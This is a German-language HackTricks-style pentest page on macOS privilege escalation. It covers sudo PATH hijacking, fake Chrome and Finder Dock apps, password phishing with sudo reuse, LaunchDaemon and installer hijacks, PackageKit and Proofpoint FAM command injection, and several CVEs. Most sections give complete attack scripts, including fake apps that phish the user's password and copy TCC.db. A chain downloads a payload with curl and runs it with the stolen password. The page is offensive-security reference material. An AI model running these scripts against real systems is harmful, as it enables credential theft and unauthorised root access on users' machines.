# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOS-Berechtigungserweiterung

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC-Berechtigungserweiterung

Wenn Sie nach einer TCC-Berechtigungserweiterung suchen, gehen Sie zu:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux-Berechtigungserweiterung

Viele Techniken zur Berechtigungserweiterung, die Linux oder andere Unix-ähnliche Systeme betreffen, funktionieren auch unter macOS. Siehe:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interaktion mit dem Benutzer

### Sudo-Hijacking

Die ursprüngliche [Sudo-Hijacking-Technik finden Sie im Beitrag zur Linux-Berechtigungserweiterung](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

macOS **behält jedoch** den **`PATH`** des Benutzers bei, wenn dieser **`sudo`** ausführt. Das bedeutet, dass sich dieser Angriff auch ausführen lässt, indem man **andere Binärdateien kapert** , die das Opfer bei der **Verwendung von sudo:** noch ausführt.

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Beachten Sie, dass ein Benutzer, der das Terminal verwendet, mit hoher Wahrscheinlichkeit **Homebrew installiert hat**. Daher lassen sich auch Binärdateien in **`/opt/homebrew/bin`** kapern.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Dock-Imitation

Mit etwas **Social Engineering** könnten Sie beispielsweise **Google Chrome im Dock imitieren** und tatsächlich Ihr eigenes Skript ausführen:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Einige Vorschläge:

- Prüfen Sie, ob Chrome im Dock vorhanden ist. Falls ja, **entfernen** Sie diesen Eintrag und **fügen** Sie den **gefälschten** **Chrome-Eintrag an derselben Position** im Dock-Array hinzu.

<details>
<summary>Skript zur Imitation von Chrome im Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Einige Vorschläge:

- Sie **können den Finder nicht aus dem Dock entfernen**. Wenn Sie ihn also zum Dock hinzufügen möchten, können Sie den gefälschten Finder direkt neben dem echten platzieren. Dazu müssen Sie **den gefälschten Finder-Eintrag am Anfang des Dock-Arrays hinzufügen**.
- Eine andere Möglichkeit ist, ihn nicht im Dock abzulegen, sondern einfach zu öffnen. „Finder möchte Finder steuern“ wirkt nicht besonders ungewöhnlich.
- Eine andere Möglichkeit, **ohne Passwortabfrage Root-Rechte zu erlangen** , ohne dass ein schreckliches Dialogfeld erscheint, besteht darin, den Finder tatsächlich nach dem Passwort für eine privilegierte Aktion fragen zu lassen:
  - Den Finder auffordern, eine neue **`/etc/pam.d`** -Datei **`sudo`** zu kopieren (im Dialog zur Passworteingabe steht dann „Finder möchte sudo kopieren“).
  - Den Finder auffordern, ein neues **Autorisierungs-Plugin** zu kopieren (Sie können den Dateinamen so festlegen, dass im Dialog zur Passworteingabe „Finder möchte Finder.bundle kopieren“ steht).

<details>
<summary>Skript zur Imitation des Finders im Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Phishing mit Passwortabfrage + Wiederverwendung von sudo

Schadsoftware missbraucht häufig Benutzerinteraktionen, um ein **für sudo geeignetes Passwort abzufangen** und es programmgesteuert wiederzuverwenden. Ein typischer Ablauf:

1. Den angemeldeten Benutzer mit `whoami` ermitteln.
2. **Passwortabfragen wiederholen** , bis `dscl . -authonly "$user" "$pw"` erfolgreich ist.
3. Die Zugangsdaten zwischenspeichern (z. B. unter `/tmp/.pass`) und privilegierte Aktionen mit `sudo -S` ausführen (Passwort über stdin).

Beispiel für eine minimale Befehlskette:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Das gestohlene Passwort kann anschließend wiederverwendet werden, um die Gatekeeper-Quarantäne mit **`xattr -c` aufzuheben**, LaunchDaemons oder andere privilegierte Dateien zu kopieren und zusätzliche Stufen nicht interaktiv auszuführen.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Abgefangene Passwörter über PAM überprüfen

Eine wie ein natives Dialogfeld wirkende Eingabeaufforderung für sichere Texteingabe kann ein mögliches Kontopasswort erfassen und es im selben Prozess über PAM überprüfen, statt `dscl`, `security` oder `osascript` zu starten. Der Aufrufer startet mit `pam_start` eine PAM-Transaktion, übergibt das mögliche Passwort über einen Conversation-Callback, ruft `pam_authenticate` auf und beendet die Transaktion mit `pam_end`. Bei einer fehlgeschlagenen Prüfung kann erneut das Passwortfeld angezeigt werden; eine erfolgreiche Prüfung bestätigt das Passwort, ohne einen separaten Verifizierungsprozess zu starten. Die PAM-Authentifizierung allein **verleiht dem Aufrufer keine** erweiterten Rechte und autorisiert keine privilegierten Vorgänge.<sup>[[9]](#references)[[10]](#references)</sup>

Wenn das Anmelde- und das Schlüsselbundpasswort übereinstimmen, kann das abgefangene Passwort auch für Vorgänge verwendbar sein, die das aktuelle Schlüsselbundpasswort erfordern; siehe [Einschränkungen bei Schlüsselbund-ACLs und Partitionslisten](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Neuere macOS-spezifische Angriffsvektoren (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Das veraltete `AuthorizationExecuteWithPrivileges` ist weiterhin nutzbar

`AuthorizationExecuteWithPrivileges` ist seit Version 10.7 veraltet, **funktioniert aber weiterhin unter Sonoma/Sequoia**. Viele kommerzielle Updater rufen `/usr/libexec/security_authtrampoline` mit einem nicht vertrauenswürdigen Pfad auf. Ist die Zieldatei für den Benutzer beschreibbar, kann man einen Trojaner einschleusen und die legitime Eingabeaufforderung ausnutzen:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Mit den **oben beschriebenen Tarntricks** lässt sich ein glaubwürdiger Passwortdialog anzeigen.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Triage privilegierter Helfer und XPC-Dienste

Viele moderne macOS-Privesc-Lücken in Drittanbieter-Software folgen demselben Muster: Ein **LaunchDaemon mit Root-Rechten** stellt einen **Mach/XPC-Dienst** aus **`/Library/PrivilegedHelperTools`** bereit, und der Helfer **überprüft den Client nicht**, überprüft ihn **zu spät** (PID-Race) oder stellt eine **Methode mit Root-Rechten** bereit, die einen **vom Benutzer kontrollierten Pfad bzw. ein Skript** verarbeitet. Diese Fehlerklasse steckt hinter vielen aktuellen Sicherheitslücken in Helfern von VPN-Clients, Spiele-Launchern und Updatern.<sup>[[2]](#references)</sup>

Kurze Checkliste für die Triage:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Besondere Aufmerksamkeit verdienen Helfer, die:

- auch **nach der Deinstallation** weiterhin Anfragen annehmen, weil der Job in `launchd` geladen blieb
- Skripte ausführen oder Konfigurationen aus **`/Applications/...`** oder anderen Pfaden lesen, die für Benutzer ohne Root-Rechte beschreibbar sind
- sich auf eine **PID-basierte** oder **ausschließlich auf die Bundle-ID gestützte** Peer-Validierung verlassen, die anfällig für Race Conditions sein kann

Weitere Informationen zu Fehlern bei der Autorisierung von Hilfsprogrammen finden Sie auf [dieser Seite](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Dateisystempfade, die an eine Root-Shell übergeben werden

Ein privilegierter Dateiüberwachungsagent kann aus einer gewöhnlichen Dateierstellung Codeausführung machen, wenn er den Pfad `srcFile` oder `trgfile` des Ereignisses in einen Befehl einfügt und ihn mit `NSTask` als `/bin/bash -c` ausführt. In den gemeldeten Versionen 4.4.3.148–5.0.1 des Proofpoint-ITM-macOS-Agenten tat der FAM-Dienst mit Root-Rechten genau dies, wenn OneDrive Known Folder Move (KFM) Änderungen in einem verwalteten Verzeichnis `~/Documents` oder `~/Desktop` meldete. Doppelte Anführungszeichen um den Pfad schützten ihn **nicht** : Bash wertet `$(...)` und Backticks weiterhin innerhalb doppelter Anführungszeichen aus.<sup>[[11]](#references)</sup>

Stellen Sie bei einem autorisierten Test sicher, dass FAM als Root ausgeführt wird und Ereignisse aus einem von OneDrive KFM verwalteten Verzeichnis empfängt. Der kontrollierte Dateiname muss die Shell-Syntax wörtlich enthalten, ohne sie in der Shell auszuführen, die die Datei erstellt. Ein Dateiname kann kein `/` enthalten, daher lässt sich eine Substitution, die einen Pfad enthält, nicht als einzelner Dateiname verwenden. Überprüfen Sie die effektive Identität des Dienstes, anstatt sie aus den Eigentumsverhältnissen einer Markierungsdatei abzuleiten.<sup>[[11]](#references)</sup>

**Nicht funktionierender Dateinamen-Test:** Das folgende Beispiel erstellt die beabsichtigte Datei nicht. Das `/` in der wörtlichen Substitution wird als Pfadtrennzeichen und nicht als Teil eines Dateinamens behandelt. Daher kann der abschließende Lesevorgang keine Root-Ausführung nachweisen.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Derselbe Fehler beim Übergeben eines Pfads an die Shell trat auch bei Prüfungen von Microsoft-Information-Protection-(MIP-)Bezeichnungen für Dateien vom Typ `.docx`, `.xlsx` und `.pptx` auf: `OITMIPLabels.initWithFile:` erstellte einen Shell-Befehl für `/usr/bin/file`, während `getXMLFromDoc:` einen Befehl für `unzip -p` und `docProps/custom.xml` erstellte. Dies ist ein **alternativer Auslöser derselben Injection**, keine separate Exploit-Primitiv. Stellen Sie vor dem Test sicher, dass die Funktion zur Verarbeitung von Bezeichnungen die kontrollierte Datei tatsächlich verarbeitet.<sup>[[11]](#references)</sup>

Untersuchen Sie für eine Binäranalyse die Aufrufstellen von `NSTask setLaunchPath:` im ARM64-Mach-O-Agenten, verfolgen Sie die Verwendungen der Zeichenfolge `/bin/bash` und führen Sie die Argumente von `NSString stringWithFormat:` zu Dateisystemereignissen oder Dokumentpfaden zurück. Verwenden Sie `fs_usage`, um die Dateierstellung, die Zustellung durch FileProvider und die Verarbeitung durch den Dienst miteinander abzugleichen. Die gemeldeten Methoden verwendeten dasselbe Shell-Startmuster. Grundlagen zum Nachverfolgen finden Sie unter [macOS-App-Inspektion](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Vererbung der PackageKit-Skriptumgebung (CVE-2024-27822)

Bis Apple das Problem in **Sonoma 14.5**, **Ventura 13.6.7** und **Monterey 12.7.5** behoben hatte, konnten vom Benutzer gestartete Installationen über **`Installer.app`** / **`PackageKit.framework`** **PKG-Skripte als Root innerhalb der Umgebung des aktuellen Benutzers ausführen**. Das bedeutet, dass ein Paket mit **`#!/bin/zsh`** die **`~/.zshenv`** des Angreifers laden und als **Root** ausführen würde, wenn das Opfer das Paket installiert.<sup>[[3]](#references)</sup>

Das ist besonders interessant als **Logikbombe**: Man braucht lediglich einen Fuß in der Tür des Benutzerkontos und eine beschreibbare Shell-Startdatei; dann wartet man, bis der Benutzer ein anfälliges **zsh-basiertes** Installationsprogramm ausführt. Dies gilt im Allgemeinen **nicht** für **MDM/Munki** -Deployments, da diese in der Umgebung des Root-Benutzers ausgeführt werden.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Wenn Sie tiefer in den Missbrauch installerspezifischer Funktionen einsteigen möchten, sehen Sie sich auch [diese Seite](macos-files-folders-and-binaries/macos-installers-abuse.md) an.

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Kollision von Installationszielen über `.localized`

Einige Installationsprogramme von Drittanbietern registrieren einen LaunchDaemon mit Root-Rechten, dessen ausführbare Datei über einen festen Pfad innerhalb von `/Applications/Target.app` referenziert wird. Kann ein Angreifer dieses Bundle zuerst mit einer **anderen Bundle-ID** erstellen, bewahrt Installer möglicherweise das Täuschungs-Bundle auf und legt die echte App unter `/Applications/Target.localized/Target.app` ab. Der Daemon verweist weiterhin auf den ursprünglichen Pfad. Daher kann später eine vom Angreifer kontrollierte ausführbare Datei im Täuschungs-Bundle als Root ausgeführt werden.<sup>[[8]](#references)</sup>

Die wichtigsten Voraussetzungen sind:<sup>[[8]](#references)</sup>

1. Der Angreifer kann den erwarteten Anwendungspfad erstellen oder kontrollieren.
2. Das Paket entfernt das kollidierende Bundle nicht.
3. Der privilegierte Auftrag verwendet einen fest codierten Pfad innerhalb dieses Bundles.
4. Der Benutzer oder ein MDM-Workflow installiert das Paket und registriert den Auftrag.

Suchen Sie nach verschobenen Bundles und überprüfen Sie anschließend die LaunchDaemon-Ziele mithilfe der Aufzählungsschleife im nächsten Abschnitt:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Ein sichereres Installationsprogramm ermittelt den endgültigen Bundle-Speicherort und legt privilegierte ausführbare Dateien an einem Root gehörenden Speicherort wie `/Library/PrivilegedHelperTools` ab. Außerdem sollte es vor der Registrierung oder dem Start des Auftrags die Eigentümerschaft und Codesignatur überprüfen.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Übernahme eines LaunchDaemon-Ziels mit Schreibrechten

Eine LaunchDaemon-Plist kann Root gehören, während ihr `Program`- oder erster `ProgramArguments`-Eintrag auf ein Verzeichnis verweist, in das ein Benutzer schreiben kann. Überprüfen Sie den **gesamten Pfad**, nicht nur die Berechtigungen der ausführbaren Datei. Ist das übergeordnete Verzeichnis beschreibbar, kann ein Angreifer möglicherweise eine Root gehörende ausführbare Datei umbenennen und am selben Pfad einen Ersatz erstellen. Der Ersatz wird beim nächsten Start des Auftrags als Root ausgeführt. Ein Neustart oder ein gewöhnlicher Dienstneustart genügt. Der Angreifer benötigt keine Berechtigung, um `launchctl bootstrap` in der Systemdomäne auszuführen.<sup>[[7]](#references)</sup>

Zähle zuerst jedes Ziel und dessen unmittelbares übergeordnetes Verzeichnis auf:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Wenn die Datei oder ihr übergeordnetes Verzeichnis beschreibbar ist, sichere die ursprüngliche Binärdatei und ersetze den Pfad durch eine ausführbare Payload. Warte dann, bis der bereits geladene Daemon neu gestartet wird.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU-SMR-Race um Credential-Zeiger (CVE-2025-24118)

Der anfällige Pfad `kauth_cred_proc_update` aktualisierte `proc_ro.p_ucred` mithilfe der nicht atomaren API `zalloc_ro_mut`, während SMR-Leser den Zeiger ohne Sperre auslasen. Der öffentlich verfügbare Trigger verwendet eine speziell vorbereitete setgid-Binärdatei. Ein Thread wechselt zwischen seiner realen und seiner effektiven Gruppen-ID, während ein anderer Thread wiederholt einen Systemaufruf wie `getgid()` ausführt.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Betrachte dies als **Race-Primitive**, nicht als fertigen Root-Exploit. Der veröffentlichte PoC demonstriert einen zerrissenen Credential-Zeiger. Häufig endet dies mit einer Kernel-Panik. Der Sicherheitsforscher konnte die Beschädigung nur auf Intel reproduzieren und bot keine deterministische Kontrolle über das daraus entstehende Credential-Objekt. Apple änderte die Aktualisierung in macOS 15.3 zu einem atomaren Zeigeraustausch.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>SIP-Umgehung über den Migrationsassistenten („Migraine“, CVE-2023-32369)

Selbst wenn du bereits Root-Rechte hast, verhindert SIP weiterhin Schreibzugriffe auf Systemverzeichnisse. Der **Migraine** -Fehler missbraucht die Berechtigung des Migrationsassistenten `com.apple.rootless.install.heritable`, um einen Kindprozess zu starten, der die SIP-Umgehung erbt und geschützte Pfade überschreibt (z. B. `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Die Angriffskette:

1. Erlange Root-Rechte auf einem laufenden System.
2. Bringe `systemmigrationd` mit einem manipulierten Zustand dazu, eine vom Angreifer kontrollierte Binärdatei auszuführen.
3. Nutze die geerbte Berechtigung, um SIP-geschützte Dateien zu verändern; die Änderungen bleiben auch nach einem Neustart bestehen.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Einschleusen von NSPredicate-/XPC-Ausdrücken (Fehlerklasse CVE-2023-23530/23531)

Mehrere Apple-Daemons akzeptieren **NSPredicate** -Objekte über XPC und prüfen lediglich das vom Angreifer kontrollierte Feld `expressionType`. Mit einem Prädikat, das beliebige Selektoren auswertet, lässt sich **Code in XPC-Diensten mit Root-/Systemrechten ausführen** (z. B. `coreduetd`, `contextstored`). In Kombination mit einer anfänglichen Umgehung der App-Sandbox ermöglicht dies eine **Rechteausweitung ohne Benutzerabfragen**. Suche nach XPC-Endpunkten, die Prädikate deserialisieren und keine robuste Besucherimplementierung besitzen.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC – Rechteausweitung zu Root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 – TCC-Umgehung und Rechteausweitung durch mount_apfs

**Jeder Benutzer** (auch nicht privilegierte Benutzer) kann mit `-o noowners` einen Time-Machine-Schnappschuss erstellen und einbinden und **auf ALLE Dateien** dieses Schnappschusses zugreifen, wobei die Eigentümerprüfungen auf dem Live-Volume umgangen werden. Die einzige erforderliche Berechtigung besteht darin, dass die verwendete Anwendung (z. B. `Terminal`) über **vollen Festplattenzugriff** (`kTCCServiceSystemPolicyAllfiles`) verfügt.

Die Befehle und die vollständige Erklärung finden Sie auf der Seite zu TCC-Umgehungen:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Sensible Informationen

Dies kann zur Rechteausweitung genutzt werden:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Pentest Partners – 2025, das Jahr des Infostealers](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: AWS Client VPN für macOS – lokale Rechteausweitung](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: Rechteausweitung durch macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft-„Migraine“-SIP-Umgehung (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center – Eine neue Klasse von Fehlern zur Rechteausweitung unter macOS und iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [LaunchDaemon-Hijacking: Rechteausweitung und Persistenz durch unsichere Ordnerberechtigungen](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [macOS-LPE über das Verzeichnis .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs – PamStealer: macOS-Malware tarnt sich als Zwischenablage-App](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist – MacSync unter der Lupe](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox – Proofpoint ITM: Root-Command-Injection unter macOS über FAM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
